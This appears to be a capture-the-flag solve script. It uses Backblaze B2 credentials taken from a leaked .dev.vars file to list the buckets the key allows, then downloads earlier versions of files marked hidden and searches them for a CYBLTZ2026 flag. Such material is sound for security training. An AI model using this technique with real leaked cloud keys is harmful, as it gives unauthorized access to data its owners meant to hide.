# /// script
# requires-python = ">=3.11"
# dependencies = ["b2sdk>=2.13,<3"]
# ///
"""tessera-hq/docs, the B2 half: use the key from the leaked .dev.vars to find the flag.

uv run sol/solve.py <B2_KEY_ID> <B2_APP_KEY>
"""

import io
import re
import sys

from b2sdk.v3 import B2Api, InMemoryAccountInfo

key_id, app_key = sys.argv[1:3]
api = B2Api(InMemoryAccountInfo())
api.authorize_account(key_id, app_key)
allowed = api.account_info.get_allowed()
print("capabilities:", allowed["capabilities"])

# The key is restricted to named buckets, and they're listed in its permissions.
for bucket in (api.get_bucket_by_name(b["name"]) for b in allowed["buckets"]):
    print(f"bucket {bucket.name}")
    # latest_only=False is `b2 ls --versions`: a hidden file keeps its old uploads, listed
    # just after the hide marker (versions come newest first).
    hidden = set()
    for fv, _ in bucket.ls(latest_only=False, recursive=True):
        if fv.action == "hide":
            hidden.add(fv.file_name)
        if fv.action != "upload" or fv.file_name not in hidden:
            continue
        print(f"  {fv.file_name} is hidden; downloading its earlier version {fv.id_}")
        buf = io.BytesIO()
        api.download_file_by_id(fv.id_).save(buf)
        if flag := re.search(rb"CYBLTZ2026\{[^}]+\}", buf.getvalue()):
            print(flag.group().decode())
            sys.exit(0)

sys.exit("no flag found")
